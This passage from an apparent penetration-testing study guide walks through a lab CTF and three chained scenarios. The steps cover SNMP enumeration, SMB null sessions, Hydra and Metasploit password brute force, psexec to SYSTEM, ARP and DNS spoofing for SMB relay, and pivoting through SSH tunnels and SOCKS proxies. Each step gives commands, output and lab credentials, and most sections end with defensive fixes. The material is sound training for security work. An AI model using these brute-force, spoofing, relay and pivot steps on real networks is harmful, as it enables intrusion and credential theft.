  1.3.6.1.4.1.8072.1.3.2.2.1.3.4.100.105.97.103
```

Output (wrapped here for width):

```text
iso.3.6.1.4.1.8072.1.3.2.2.1.3.4.100.105.97.103 = STRING:
"/etc/snmp/.flag2"
```

- The value is the path of the file the `diag` command reads.
- `snmpget` on the same OID returns the same path. The output OID is the
  one that holds the contents.

**Useful variations:**

- Grep for several words: `grep -iE "flag|token|pass|account" snmp`
- Walk only the extend table:
  `snmpwalk -v1 -c mngt host .1.3.6.1.4.1.8072.1.3.2`
- Decode an index by hand: split the numbers, drop the first, and read the
  rest as ASCII.

**Common mistakes and fixes:**

- Using `public` and giving up. Fix: try `private`, `secret`, `mngt`,
  `manager`, and the company name.
- Grepping the live walk instead of a saved file. Fix: save first, then
  grep. A second walk costs time and may be rate-limited.
- Reading the path OID as the flag. Fix: the path is
  `nsExtendOutput1Line`; the value is in `nsExtendOutputFull` or the
  output line OID.
- Forgetting that the index encodes the command name. Fix: decode it, and
  you can query any extend entry directly.

**Worked example.** `snmpwalk` with `mngt` returns a path `/etc/snmp/...`.
You save the enterprise branch, grep for `flag2`, and find the OID. You
run `snmpget` on the output OID and get Flag2. A second grep for `account`
gives you `svc_backup`, which is the next task.

**Lab question angle:** "Which community string worked?" Answer: `mngt`.
"Which OID branch holds command output in Net-SNMP?" Answer:
`.1.3.6.1.4.1.8072.1.3.2`, the extend table.

**Why it works and how defenders stop it:** the extend table is a feature,
and a weak community string exposes it. Defenders use SNMPv3, strong
strings, and never expose secrets through extend.

**Memory aid:** Walk, grep, decode the index, get the value.

### 3.21 CTF: The Null Session and Flag 3

**In one line:** Samba lists its shares to an anonymous client, and the
public share holds a notice with the third flag.

**Theory in simple words.** Task 3 says the host shares files and some of
them are open to anyone. That is a null session on Samba. The tool is
`smbclient` with `-N`, which sends no password.

The notes also show a Metasploit `smb_login` run before the manual steps.
It reports one successful credential. That is the same `svc_backup`
account from SNMP, found by brute force. Both paths reach the same place.

Analogy: the public share is the noticeboard in the lobby. Anyone can
read it, and someone pinned a token to it by mistake.

**How it works:**

1. List the shares with no credentials.
2. Connect to each share that allows anonymous access.
3. List the files.
4. Download the interesting one.
5. Read it locally.

**Hands-on: list, connect, read.**

Command 1, the Metasploit path. The notes show only the end of the module
output, so the settings below are the standard setup for this account:

```bash
use auxiliary/scanner/smb/smb_login
set RHOSTS target1.ine.local
set SMBUser svc_backup
set PASS_FILE /usr/share/wordlists/rockyou.txt
run
```

Output:

```text
[*] target1.ine.local:445 - Scanned 1 of 1 hosts (100% complete)
[*] target1.ine.local:445 - Bruteforce completed, 1 credential
    was successful.
[*] target1.ine.local:445 - You can open an SMB session with these
    credentials and CreateSession set to true
[*] Auxiliary module execution completed
```

- `smb_login` is the Metasploit equivalent of Hydra's SMB module.
- `1 credential was successful` confirms the account and password.
- The capture does not print which credential worked. The next task uses
  `svc_backup`, so that is the account to try.

Command 2, list shares anonymously:

```bash
smbclient -L //target1.ine.local -N
```

Output (the share names are confirmed on page 33; this listing itself is
not captured in the notes):

```text
        Sharename       Type      Comment
        ---------       ----      -------
        public          Disk
        backup          Disk
        IPC$            IPC       IPC Service
```

- `-N` is the null session. No username, no password.
- `public` is the open share. `backup` is the restricted one.
- `IPC$` is always there. It carries RPC, not files.

Command 3, connect to the public share:

```bash
smbclient //target1.ine.local/public -N
```

Output:

```text
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Nov 17 21:42:29 2026
  ..                                  D        0  Tue Nov 17 21:42:29 2026
  notice_to_staff.txt                 N      325  Tue Nov 17 21:42:29 2026

        1981311780 blocks of size 1024. 278110548 blocks available
```

- The `smb: \>` prompt is the smbclient shell. It works like FTP.
- `ls` lists the directory.
- `notice_to_staff.txt` is 325 bytes. That is the file to take.

Command 4, the wrong way to read it:

```bash
type notice_to_staff.txt
```

Output:

```text
type: command not found
```

- `type` is a Windows command. smbclient does not have it.
- The notes keep this line because it is a real result and a common
  mistake. Use `get` and read the file locally.

Command 5, download and read:

```bash
get notice_to_staff.txt
exit
cat notice_to_staff.txt
```

Output (the transfer line is wrapped here for width):

```text
getting file \notice_to_staff.txt of size 325 as
notice_to_staff.txt (158.7 KiloBytes/sec)
ASHCROFT LOGISTICS - STAFF NOTICE (PUBLIC)
Reminder: the general 'public' share is world-readable. Do NOT place
sensitive files here. Backup Operators: use the restricted 'backup'
share (credentialed access only).
Perimeter self-check token: Flag3_af431dc2717b448796633718fe6f1c0c
```

How to read it:

- `get` downloads to the current local directory.
- `exit` leaves smbclient.
- `cat` reads the local copy.
- The notice names the restricted share and gives Flag3. It also tells
  you the next step: the `backup` share needs a credential.

**Useful variations:**

- One command, no prompt:
  `smbclient //target1.ine.local/public -N -c "ls; get notice_to_staff.txt"`
- List recursively: `smbclient //host/share -N -c "recurse; ls"`
- Try every share: loop over `public`, `backup`, `dropbox`, `sql-backups`.

**Common mistakes and fixes:**

- Typing Windows commands inside smbclient. Fix: use `ls`, `cd`, `get`,
  `put`, `exit`.
- Forgetting `-N`. Fix: smbclient prompts for a password and the null
  session never happens.
- Reading the file inside smbclient. Fix: `get` it, `exit`, then `cat` it.

**Worked example.** You list shares with `-N`, see `public` and `backup`,
connect to `public`, and download `notice_to_staff.txt`. The notice gives
Flag3 and names `backup` as the restricted share. You already have
`svc_backup` from SNMP, so task 4 is next.

**Lab question angle:** "Which flag is on the public share?" Answer:
Flag3. "Which share needs a credential?" Answer: `backup`.

**Why it works and how defenders stop it:** Samba allows anonymous
listing by default in some configurations. Defenders set
`restrict anonymous = yes`, remove world-readable shares, and audit share
permissions.

**Memory aid:** `-N` for null, `get` to take, `cat` to read.

### 3.22 CTF: svc_backup and Flag 4

**In one line:** The account from SNMP opens the restricted share, and the
notes inside name the second server and the way in.

**Theory in simple words.** Task 4 says one share is reserved for a
specific account, and the management layer already told you who. That is
`svc_backup`. You authenticate with `-U svc_backup` and the password from
the brute force.

The file inside is more valuable than the flag. It names `target2.ine.local`
as `FILE@2`, says that host only accepts file-share connections from
`BR-EDGE@1` (this host), and says maintenance is done by hopping through
this host because `svc_backup` has SSH here.

Analogy: the backup notes are a delivery note that names the next
warehouse and says the gate only opens for this truck.

**How it works:**

1. Connect to the restricted share with the account.
2. List the files.
3. Download the notes.
4. Read the notes for the flag and the next host.
5. Confirm that the account also works over SSH.

**Hands-on: authenticate and read.**

Command 1, connect:

```bash
smbclient //target1.ine.local/backup -U svc_backup
```

Output:

```text
Password for [WORKGROUP\svc_backup]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Nov 17 21:42:29 2026
  ..                                  D        0  Tue Nov 17 21:42:29 2026
  backup_notes.txt                    N      462  Tue Nov 17 21:42:29 2026

        1981311780 blocks of size 1024. 278110264 blocks available
```

- `-U svc_backup` sets the username. smbclient prompts for the password.
- `backup_notes.txt` is 462 bytes. That is the target.
- The block count differs from the public share by a few blocks because
  the two listings were taken at different times.

Command 2, download and read:

```bash
get backup_notes.txt
exit
cat backup_notes.txt
```

Output (the transfer line is wrapped here for width):

```text
getting file \backup_notes.txt of size 462 as backup_notes.txt
(451.1 KiloBytes/sec)
ASHCROFT LOGISTICS - BACKUP OPERATIONS (RESTRICTED)
Backup token: Flag4_574b5cc5911c49fa87125c48827f8a13
Internal targets reached from this host during nightly jobs:
FILE@2 target2.ine.local
Note: FILE@2 only accepts file-share connections originating FROM this
host (BR-EDGE@1). Direct access from anywhere else is refused.
Maintenance is performed by hopping through this host (svc_backup has
SSH here).
```

How to read it:

- `Backup token:` is Flag4.
- `FILE@2 target2.ine.local` is the next host.
- `only accepts ... FROM this host` is the reason you need a tunnel.
- `svc_backup has SSH here` is the way in.

Command 3, confirm the SSH account:

```bash
ssh svc_backup@target1.ine.local
```

Output:

```text
svc_backup@target1:~$
```

- The prompt confirms the account works over SSH with the same password.
- You are now on the first host as a normal user, not root. That is enough
  for the tunnel.

Command 4, check what the host has:

```bash
ping target2.ine.local
nmap
nslookup target2.ine.local
```

Output:

```text
-bash: ping: command not found
-bash: nmap: command not found
-bash: nslookup: command not found
```

How to read it:

- The host is minimised. The common network tools are not installed.
- That is not a blocker. You do not need them on the target. You need a
  way to resolve the name and a way to forward a port.
- `getent hosts` and `cat /etc/hosts` work, and both are in 3.23.

**Useful variations:**

- Use the password inline: `smbclient //host/backup -U svc_backup%pass`
- List the share with Metasploit:
  `use auxiliary/scanner/smb/smb_enumshares`
- Check SSH access with a command instead of a shell:
  `ssh svc_backup@target1.ine.local id`

**Common mistakes and fixes:**

- Using the workgroup in the username. Fix: `-U svc_backup`, not
  `-U ASHCROFT\svc_backup`, unless the server asks.
- Forgetting the password prompt. Fix: smbclient waits for it. Type it and
  press Enter.
- Trying to scan from the target. Fix: the tools are missing. Do the
  scanning from Kali through the tunnel.
- Reading the note as a dead end. Fix: it names the next host and the
  constraint. That is the plan.

**Worked example.** You connect to `backup` as `svc_backup`, download
`backup_notes.txt`, and read Flag4. The note says `target2.ine.local` only
accepts connections from this host. You SSH in as `svc_backup` and find
the host minimised. The next step is to resolve the name and build a
tunnel.

**Lab question angle:** "Which account opens the backup share?" Answer:
`svc_backup`. "Why can you not reach target2 directly?" Answer: it only
accepts SMB connections that originate from target1.

**Why it works and how defenders stop it:** one credential is reused for
SMB and SSH, and the backup notes are stored on the share they describe.
Defenders separate service accounts, restrict share contents, and avoid
putting topology notes in files.

**Memory aid:** The note names the next host and the rule that guards it.

### 3.23 CTF: The SSH Tunnel and Flag 5

**In one line:** Resolve the second host from the first one, then use an
SSH tunnel or a direct connection from that host to reach its shares.

**Theory in simple words.** Task 5 says the second server trusts your
foothold. The note in 3.22 said it only accepts connections from
`BR-EDGE@1`, which is target1. So you have two ways to reach it:

- Run the SMB client on target1. The connection originates there, so the
  rule is satisfied.
- Build an SSH tunnel from Kali to target1, and forward a local port to
  target2's port 445. Then a tool on Kali connects to its own localhost
  and the traffic exits from target1.

The notes show both. The tunnel command is run from Kali. The `smbclient`
commands are typed at the `svc_backup@target1` prompt, which is a shell on
target1. That is why `smbclient -L //127.0.0.1 -N -p 4450` fails there:
the tunnel listener is on Kali's localhost, not on target1's.

Analogy: the tunnel is a phone line installed in your office that dials
out from the other building. If you are already standing in the other
building, you do not need the phone line. You can just talk.

**How it works:**

1. Resolve the second host from the first one.
2. Read `/etc/hosts` if DNS is not available.
3. Open an SSH session to target1 with `-L` to forward a local port.
4. From Kali, connect to `127.0.0.1:<local port>`.
5. From target1, connect to the second host directly.
6. List the shares and read the guest share.

**Hands-on: resolve, tunnel, list.**

Command 1, resolve the name:

```bash
cat /etc/hosts
getent hosts target2.ine.local
```

Output:

```text
127.0.0.1 localhost
::1 localhost ip6-localhost ip6-loopback
fe00::0 ip6-localnet
ff00::0 ip6-mcastprefix
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
192.85.138.3 target1.ine.local target1
192.131.54.2 target1.ine.local target1
192.85.138.2 INE
192.85.138.3 target1.ine.local
192.131.54.3 target2.ine.local
```

How to read it:

- The file has two entries for `target1.ine.local`, 192.85.138.3 and
  192.131.54.2. The notes reproduce the duplicate exactly as printed.
- `getent hosts` returns `192.131.54.3 target2.ine.local`. That is the
  address you need.
- `getent` works on a minimised host because it is part of glibc, not a
  separate package.

Command 2, the tunnel:

```bash
ssh -L 4450:192.131.54.3:445 svc_backup@target1.ine.local
```

Part by part:

- `-L 4450:192.131.54.3:445` forwards local port 4450 to
  192.131.54.3:445, through the SSH server.
- `4450` is the local port on Kali. It is unprivileged, so no sudo.
- `192.131.54.3:445` is the final destination, resolved from target1.
- `svc_backup@target1.ine.local` is the SSH account and host.

Output:

```text
svc_backup@target1.ine.local's password:
Welcome to Ubuntu 24.04.4 LTS (GNU/Linux 6.8.0-149-generic x86_64)
Last login: Tue Nov 17 16:49:18 2026 from 192.85.138.3
svc_backup@target1:~$
```

- The banner confirms Ubuntu 24.04.4 and kernel 6.8.
- The prompt is on target1, not Kali. The tunnel is open in the
  background of this session.

Command 3, the wrong address:

```bash
smbclient -L //127.0.0.1 -N -p 4450
```

Output:

```text
do_connect: Connection to 127.0.0.1 failed
(Error NT_STATUS_CONNECTION_REFUSED)
```

How to read it:

- You are on target1. `127.0.0.1` there is target1, not Kali.
- The tunnel listener is on Kali, so nothing is listening on target1's
  port 4450.
- This is the most common tunnel mistake. The `-L` listener is always on
  the client side.

Command 4, the direct path from target1:

```bash
smbclient -L //192.131.54.3 -N
```

Output:

```text
        Sharename       Type      Comment
        ---------       ----      -------
        dropbox         Disk      Internal Dropbox
        sql-backups     Disk      SQL Backups (Restricted)
        IPC$            IPC       IPC Service (FILE@2 Internal Files)
SMB1 disabled -- no workgroup available
```

How to read it:

- The connection originates from target1, so target2 accepts it.
- `dropbox` is the guest share. `sql-backups` is the restricted one.
- `SMB1 disabled` is normal on a modern Samba. The share list is still
  valid.

Command 5, read the dropbox:

```bash
smbclient //192.131.54.3/dropbox -N
```

Output:

```text
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Nov 17 16:12:30 2026
  ..                                  D        0  Tue Nov 17 16:12:30 2026
  README.txt                          N      330  Tue Nov 17 16:12:30 2026

        1981311780 blocks of size 1024. 278168120 blocks available
smb: \> get readme.txt
smb: \> exit
```

- `README.txt` is 330 bytes.
- `get readme.txt` downloads it. The notes show the transfer line with a
  speed of 322.2 KiloBytes/sec.

Command 6, read it:

```bash
cat readme.txt
```

Output:

```text
FILE@2 - DROPBOX (internal, guest-readable)
Temporary drop location for the internal segment.
Internal token: Flag5_95e8d92b4d104ed497ff5a04f6c8b4f7
DB maintenance (do not distribute):
restricted share : sql-backups
account : db_admin
password : Sql! Backup2024
```

How to read it:

- `Internal token:` is Flag5.
- The last three lines are the credentials for the final share:
  `sql-backups`, `db_admin`, and `Sql! Backup2024`.
- The password contains a space after `Sql!`. The notes flag the wide gap
  in the README and read it as a space. Try it exactly like that.

**Useful variations:**

- Use the tunnel from Kali:
  `smbclient -L //127.0.0.1 -N -p 4450` on Kali, not on target1.
- Forward with a different local port: `-L 1445:192.131.54.3:445`
- Keep the tunnel in the background: add `-f -N` to the ssh command.
- Use `ssh -D 1080` for a SOCKS proxy instead of a single port.

**Common mistakes and fixes:**

- Running the tunnel command and then testing it on the server. Fix: the
  listener is on the client. Test from Kali.
- Using `127.0.0.1` in smbclient while on target1. Fix: use the real IP,
  192.131.54.3.
- Forgetting `-N` on the guest share. Fix: the share is guest-readable,
  but smbclient still prompts without `-N`.
- Assuming the tunnel is broken because the first test failed. Fix: the
  direct connection from target1 proves the path. The tunnel is a second
  route for Kali.

**Worked example.** You read `/etc/hosts` and `getent`, get
192.131.54.3, and open the SSH tunnel. The test on 127.0.0.1 fails because
you are on target1. You connect to 192.131.54.3 directly, list the shares,
read the dropbox README, and get Flag5 plus the database credentials.

**Lab question angle:** "Why does the second host accept the connection?"
Answer: it originates from target1, which target2 trusts. "Where does an
`ssh -L` listener bind?" Answer: on the SSH client, not the server.

**Why it works and how defenders stop it:** host-based trust rules are
common in internal networks. Defenders use network segmentation and
per-share authentication instead of source-IP trust.

**Memory aid:** The tunnel listens on your side. The trust lives on their
side.

### 3.24 CTF: db_admin and Flag 6

**In one line:** The credentials in the dropbox README open the SQL backup
share, and the export inside holds the last flag.

**Theory in simple words.** Task 6 says the credentials are closer than
you think and you passed them on the way in. They were in the dropbox
README in 3.23. The account is `db_admin`, the share is `sql-backups`, and
the password is `Sql! Backup2024`.

This is the last step of the chain. It also shows a real pattern: a
guest-readable share holds a note with credentials for a restricted share.
One small leak undoes the restriction on the next one.

Analogy: the lobby noticeboard has a note that says "the safe combination
is in the top drawer". The safe was locked; the note was not.

**How it works:**

1. Connect to the restricted share with the account.
2. List the files.
3. Download the export.
4. Read the token.

**Hands-on: the last share.**

Command 1, connect:

```bash
smbclient //192.131.54.3/sql-backups -U db_admin
```

Output:

```text
Password for [ASHCROFT\db_admin]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Tue Nov 17 16:12:30 2026
  ..                                  D        0  Tue Nov 17 16:12:30 2026
  db_export.txt                       N      170  Tue Nov 17 16:12:30 2026

        1981311780 blocks of size 1024. 278142976 blocks available
```

- `-U db_admin` sets the account. The domain shown is `ASHCROFT`, the
  Samba workgroup.
- `db_export.txt` is 170 bytes. That is the only file.

Command 2, download and read:

```bash
get db_export.txt
exit
cat db_export.txt
```

Output:

```text
getting file \db_export.txt of size 170 as db_export.txt
(166.0 KiloBytes/sec)
FILE@2 - SQL BACKUPS (RESTRICTED, db_admin only)
Database export integrity token: Flag6_df50207f0bf8425f8dbbcd03f5fd0c2a
```

How to read it:

- `Database export integrity token:` is Flag6.
- The token is 32 hex characters, the same length as the other five.
- The terminal font draws `0` almost like `O`. The notes confirm these are
  zeros because the token is hex.

**Useful variations:**

- One command, no prompt:
  `smbclient //192.131.54.3/sql-backups -U db_admin -c "ls; get db_export.txt"`
- Pass the password inline:
  `smbclient //host/share -U db_admin%'Sql! Backup2024'`
- Mount the share instead of copying:
  `sudo mount -t cifs //192.131.54.3/sql-backups /mnt/db -o user=db_admin`

**Common mistakes and fixes:**

- Dropping the space in the password. Fix: use `Sql! Backup2024` exactly.
  Quote it in a shell because of the `!`.
- Using the wrong share name. Fix: `sql-backups`, with a hyphen.
- Running the command from Kali. Fix: the connection must originate from
  target1. Use the SSH session or the tunnel.
- Reading the token as octal or decimal. Fix: it is hex. Copy it as text.

**Worked example.** You connect to `sql-backups` as `db_admin`, download
`db_export.txt`, and read Flag6. The chain is complete: six flags, one
path, every technique in the module used once.

**Lab question angle:** "Where were the database credentials?" Answer: in
the guest-readable dropbox README. "Which account opens the SQL share?"
Answer: `db_admin`.

**Why it works and how defenders stop it:** a guest share held a note with
a password for a restricted share. Defenders keep credentials out of
share contents, use a secret manager, and audit guest-readable shares.

**Memory aid:** The guest share gave the key. The key opened the last
door.

## 4. Chained Scenarios

Three scenarios, each one a full path from an empty terminal to a flag.
They use the same commands as section 3, in the order the exam expects.

### Scenario A: Windows Host to SYSTEM to Internal File Server

**Goal:** start with a subnet, end with a file read from a host you cannot
reach directly.

Step 1, find the hosts:

```bash
nmap -sn 10.4.30.0/24
```

Expect three or four live addresses. Pick the one that looks like a
server, usually the lowest or the one with the most ports.

Step 2, scan it:

```bash
nmap -Pn -sS -sV -p- 10.4.30.139
```

Expect 135, 139, 445, 3389, and a range of 49152+ ports. The version
string says Windows Server 2008 R2 to 2012.

Step 3, enumerate SMB:

```bash
nmap -p445 --script smb-protocols,smb-security-mode,smb-enum-users \
  10.4.30.139
```

Expect SMB1 in the dialect list, `message_signing: disabled`, and four
accounts. Write down the enabled ones.

Step 4, guess the passwords:

```bash
hydra -L users.txt \
  -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
  10.4.30.139 smb
```

Expect three hits. `administrator:password1` is the one with the rights you
need.

Step 5, get a shell:

```bash
psexec.py administrator@demo.ine.local
```

Type the password. Expect `NT AUTHORITY\SYSTEM` and a `C:\Windows\system32>`
prompt.

Step 6, find the second network:

```bash
ipconfig
```

Expect a second interface on 10.4.26.0/20. That is the internal subnet.

Step 7, route and proxy:

```bash
run autoroute -s 10.4.26.0/20
use auxiliary/server/socks_proxy
set VERSION 4a
set SRVPORT 9050
exploit
```

Expect `Added route` and `Auxiliary module running as background job 0`.

Step 8, scan through the proxy:

```bash
proxychains nmap 10.4.26.4 -sT -Pn -sV -p 445
```

Expect 445 open with a Windows version string.

Step 9, read the share:

```bash
migrate -N explorer.exe
shell
net use D: \\10.4.26.4\Documents
dir D:
type D:\FLAG2.txt
```

Expect the flag. If `net view` or `net use` says access denied, you are
still SYSTEM. Migrate first.

**What could go wrong:** Hydra finds no password because the wordlist is
wrong. Then enumerate more users and try `rockyou.txt`. psexec fails
because the account is not a local admin. Then try the other hits.

### Scenario B: SMB Relay to SYSTEM on the File Server

**Goal:** turn a victim's file share click into a SYSTEM session without
knowing any password.

Step 1, check the target:

```bash
nmap -p445 --script smb-security-mode 172.16.5.10
```

Expect `message_signing: disabled`. If signing is on, the relay fails and
you switch to capturing and cracking.

Step 2, configure the module:

```bash
use exploit/windows/smb/smb_relay
set SRVHOST 172.16.5.101
set LHOST 172.16.5.101
set SMBHOST 172.16.5.10
exploit
```

Expect `Started service listener on 172.16.5.101:445`.

Step 3, enable forwarding:

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```

Step 4, fake the DNS record and start dnsspoof:

```bash
echo "172.16.5.101 *.sportsfoo.com" > dns
dnsspoof -i eth1 -f dns
```

Expect `listening on eth1 [udp dst port 53 ...]`.

Step 5, poison both directions, in two terminals:

```bash
arpspoof -i eth1 -t 172.16.5.5 172.16.5.1
arpspoof -i eth1 -t 172.16.5.1 172.16.5.5
```

Expect a stream of `arp reply` lines.

Step 6, wait for the victim:

```bash
sessions
```

Expect a Meterpreter session as `NT AUTHORITY\SYSTEM @ FILESERVER`.

Step 7, pivot to the second network:

```bash
run autoroute -s 10.10.10.0/24
```

Expect `Added route`. The FTP and intranet servers are now reachable
through the file server.

**What could go wrong:** no session appears. Check that the victim is
actually resolving the name to you (`dnsspoof` output), that forwarding is
on, and that the target has signing off. A Windows 7 client with SMB1 is
the easiest victim.

### Scenario C: The Six-Flag Chain

**Goal:** complete the CTF in order, one flag per task.

Step 1, full scan:

```bash
nmap -A -Pn -p- target1.ine.local
```

Expect 22, 139, 199, 445, and 13337. The unknown port is the first task.

Step 2, Flag1:

```bash
sudo nc -p 53 target1.ine.local 13337
```

Expect the NETDIAG banner, the SNMP hint, and Flag1.

Step 3, SNMP:

```bash
snmpwalk -v1 -c mngt target1.ine.local .1 > snmp
grep -iE "flag|account" snmp
snmpget -v2c -c mngt target1.ine.local \
  .1.3.6.1.4.1.8072.1.3.2.3.1.2.4.100.105.97.103
```

Expect Flag2 and the account `svc_backup`.

Step 4, Flag3:

```bash
smbclient -L //target1.ine.local -N
smbclient //target1.ine.local/public -N
```

Inside: `ls`, `get notice_to_staff.txt`, `exit`, then
`cat notice_to_staff.txt`. Expect Flag3.

Step 5, Flag4:

```bash
smbclient //target1.ine.local/backup -U svc_backup
```

Inside: `ls`, `get backup_notes.txt`, `exit`, then
`cat backup_notes.txt`. Expect Flag4 and the name `target2.ine.local`.

Step 6, Flag5:

```bash
ssh svc_backup@target1.ine.local
getent hosts target2.ine.local
smbclient -L //192.131.54.3 -N
smbclient //192.131.54.3/dropbox -N
```

Inside: `get readme.txt`, `exit`, then `cat readme.txt`. Expect Flag5 and
the `db_admin` credentials.

Step 7, Flag6:

```bash
smbclient //192.131.54.3/sql-backups -U db_admin
```

Inside: `ls`, `get db_export.txt`, `exit`, then `cat db_export.txt`.
Expect Flag6.

**What could go wrong:** the community string is not `mngt`. Try
`public`, `private`, `secret`, and the company name. The second host
refuses the connection. Check that you are on target1, not Kali.

## 5. Decision Guide and Exam Strategy

### If I see X, I try Y

| If I see | I try | Why |
|----------|-------|-----|
| 445 open | smb-protocols, smb-security-mode | Dialects and signing first |
| SMB1 offered | Check SMB1 exploits, relay | Old dialect, known bugs |
| Signing disabled | SMB relay | Relay needs no signing |
| account_used: guest | smbclient -L -N | Null session test |
| User list with RIDs | Hydra with those names | Fewer names, faster |
| 161/udp open | snmp-brute, snmpwalk | Community string is the key |
| Unknown high port | nc, read banner, low port | Custom service, custom rule |
| `unfiltered` on -sA | SYN scan the same port | Not blocked is not open |
| Host looks down | Add -Pn | ICMP is filtered |
| Second subnet in ipconfig | autoroute, socks_proxy | Pivot path |
| proxychains fails | Match port and version | Config mismatch |
| Access denied as SYSTEM | migrate explorer.exe | Machine token vs user |
| Share needs a credential | Grep notes, SNMP | Credentials leak nearby |
| Second host refuses direct | Tunnel from the first host | Source-based trust |

### Enumeration checklist for this module

1. Ping scan the subnet, then full TCP scan each live host.
2. Scan UDP 161 and the top UDP ports on servers.
3. Run `smb-protocols` and `smb-security-mode` on every 445.
4. Run `smb-enum-users` and save the names.
5. List shares with `smbclient -L` and no password.
6. Try each share with `-N` and read the small text files.
7. Run `snmp-brute`, then walk the tree and grep for `flag`, `pass`,
   `account`, `token`.
8. Check `ipconfig` or `ip a` on every host you land on.
9. Add a route for each new subnet and start one SOCKS proxy.
10. Test the proxy with a single-port `-sT` scan before a big scan.
11. Migrate to a user process before any `net` command.
12. Keep every credential, hash, and flag in one file with its source.

### Common traps

1. `unfiltered` is not `open`. An ACK scan maps the firewall, not the
   service.
2. `-Pn` makes a dead host look alive. It skips discovery, it does not
   prove the host exists.
3. `nbtscan` does not cross routers. NetBIOS name queries are broadcast.
4. The SMB1 reconnect error after `smbclient -L` is not a failure. The
   share list above it is the result.
5. Hydra on SMB runs one task at a time. Do not force `-t 16`.
6. proxychains needs `-sT`. A SYN scan cannot travel through a SOCKS
   proxy.
7. An `ssh -L` listener binds on the client. Testing it on the server
   always fails.
8. SYSTEM owns the local box but not the network. Migrate before `net
   view`.
9. `type` does not exist in smbclient. Use `get`, then `cat`.
10. The password `Sql! Backup2024` has a space. Quote it in a shell.

### Note-taking in the lab

Keep one table per host. It saves you when the exam asks for an exact
value.

| Host | Port | Finding | Next step |
|------|------|---------|-----------|
| 10.4.30.139 | 445 | SMB1, signing off, guest | Hydra, relay |
| 10.4.30.139 | 445 | admin, root, Administrator | psexec |
| 10.4.26.4 | 445 | Documents, K shares | net use |
| 10.4.25.28 | 161 | public, private, secret | snmpwalk |
| target1 | 13337 | NETDIAG, source port 53 | nc -p 53 |
| target1 | 161 | mngt, svc_backup | SMB login |
| target2 | 445 | dropbox, sql-backups | db_admin |

### Turning findings into answers

- A flag is an exact string. Copy it, do not retype it.
- A port is a number. A service is a name. Do not mix them.
- A credential is `user:password`. Keep the colon format.
- A hash is case sensitive. Keep the `$` signs and the dots.
- If the question asks "which share", answer with the share name only,
  not the path.
- If the question asks "which account", answer with the username only, not
  the domain prefix.
- If you are unsure, give the value and the command that produced it. A
  precise wrong answer is easier to correct than a vague one.

## 6. Practice

### Lab tasks

**Task 1. Find the live hosts.**

Scenario: you are given 10.4.27.0/24 and nothing else.

Do: run a ping scan, then a fast SYN scan on the host that answers.

Command: `nmap -sn 10.4.27.0/24`

Then: `nmap -Pn -sS -F 10.4.27.83`

Expect: `Host is up` and a port list with 135, 139, 445, 3389.

Answer: list every open port and the service name next to it.

**Task 2. Read an ACK scan.**

Scenario: a firewall sits in front of the host.

Do: run an ACK scan on 445 and 3389.

Command: `nmap -Pn -sA -p445,3389 10.4.27.83`

Expect: `unfiltered` on both ports.

Answer: explain why `unfiltered` does not prove the service is running.

**Task 3. Fragment and decoy.**

Scenario: a lab firewall drops plain SYN packets to 445.

Do: fragment the scan, add padding, and add two decoys.

Command:

```bash
nmap -Pn -sS -sV -p445,3389 -f --data-length 200 \
  -D 10.10.23.1,10.10.23.2 10.4.27.83
```

Expect: the same two open ports as a normal scan.

Answer: name the option that changes packet size and the option that adds
fake sources.

**Task 4. Check SMB dialects and signing.**

Scenario: port 445 is open on 10.4.30.139.

Do: run the two SMB configuration scripts.

Command:

```bash
nmap -p445 --script smb-protocols,smb-security-mode 10.4.30.139
```

Expect: a dialect list that includes SMB1, and
`message_signing: disabled`.

Answer: state whether the host is a relay candidate and why.

**Task 5. Enumerate SMB users.**

Scenario: the same host.

Do: run the user enumeration script and save the names.

Command: `nmap -p445 --script smb-enum-users.nse 10.4.30.139`

Expect: four accounts with RIDs 500, 501, 1009, and 1010.

Answer: name the two custom accounts and the built-in Administrator.

**Task 6. Brute force SMB.**

Scenario: you have a username list.

Do: run Hydra with the Metasploit password list.

Command:

```bash
hydra -L users.txt \
  -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
  10.4.30.139 smb
```

Expect: three hits, including `administrator:password1`.

Answer: report every pair in `user:password` form.

**Task 7. Get SYSTEM with psexec.**

Scenario: you have a local admin credential.

Do: connect with psexec and check your identity.

Command: `psexec.py administrator@demo.ine.local`

Then: `whoami`

Expect: `nt authority\system`.

Answer: explain which share psexec writes to and why.

**Task 8. Add a route.**

Scenario: you have a Meterpreter session on 10.4.30.139 and a second
subnet 10.4.26.0/20.

Do: add the route and list it.

Command: `run autoroute -s 10.4.26.0/20`

Then: `run autoroute -p`

Expect: `Added route ... via 10.4.30.139`.

Answer: name the subnet and the gateway host.

**Task 9. Start a SOCKS proxy.**

Scenario: the route exists, and proxychains is configured for 9050.

Do: start the proxy with the matching port and version.

Command:

```bash
use auxiliary/server/socks_proxy
set VERSION 4a
set SRVPORT 9050
exploit
```

Expect: `Auxiliary module running as background job 0`.

Answer: explain why 1080 and version 5 would fail.

**Task 10. Scan through the proxy.**

Scenario: the proxy is running.

Do: scan one port on the internal host.

Command: `proxychains nmap 10.4.26.4 -sT -Pn -sV -p 445`

Expect: `445/tcp open microsoft-ds`.

Answer: explain why `-sS` cannot be used here.

**Task 11. Map and read a share.**

Scenario: you have a shell on the first host.

Do: map the Documents share and read the flag.

Command: `net use D: \\10.4.26.4\Documents`

Then: `dir D:` and `type D:\FLAG2.txt`

Expect: `FLAG2.txt`, 70 bytes, with a token inside.

Answer: give the token.

**Task 12. Test a null session.**

Scenario: `smb-security-mode` reports `account_used: guest`.

Do: list shares with no credentials.

Command: `smbclient -L //10.0.19.243 -N`

Expect: a share list, or an access denied error.

Answer: state whether anonymous listing works, and why that matters.

**Task 13. Find and brute force SNMP.**

Scenario: a host may run SNMP.

Do: scan UDP 161 and brute force the community string.

Command: `nmap -sU -p 161 --script=snmp-brute 10.4.25.28`

Expect: `public`, `private`, and `secret` marked valid.

Answer: name the read-write string and the read-only string.

**Task 14. Walk SNMP and grep it.**

Scenario: `public` works.

Do: run every SNMP script, save the output, and grep it.

Command: `nmap -sU -p 161 --script snmp-* 10.4.25.28 > snmpinfo`

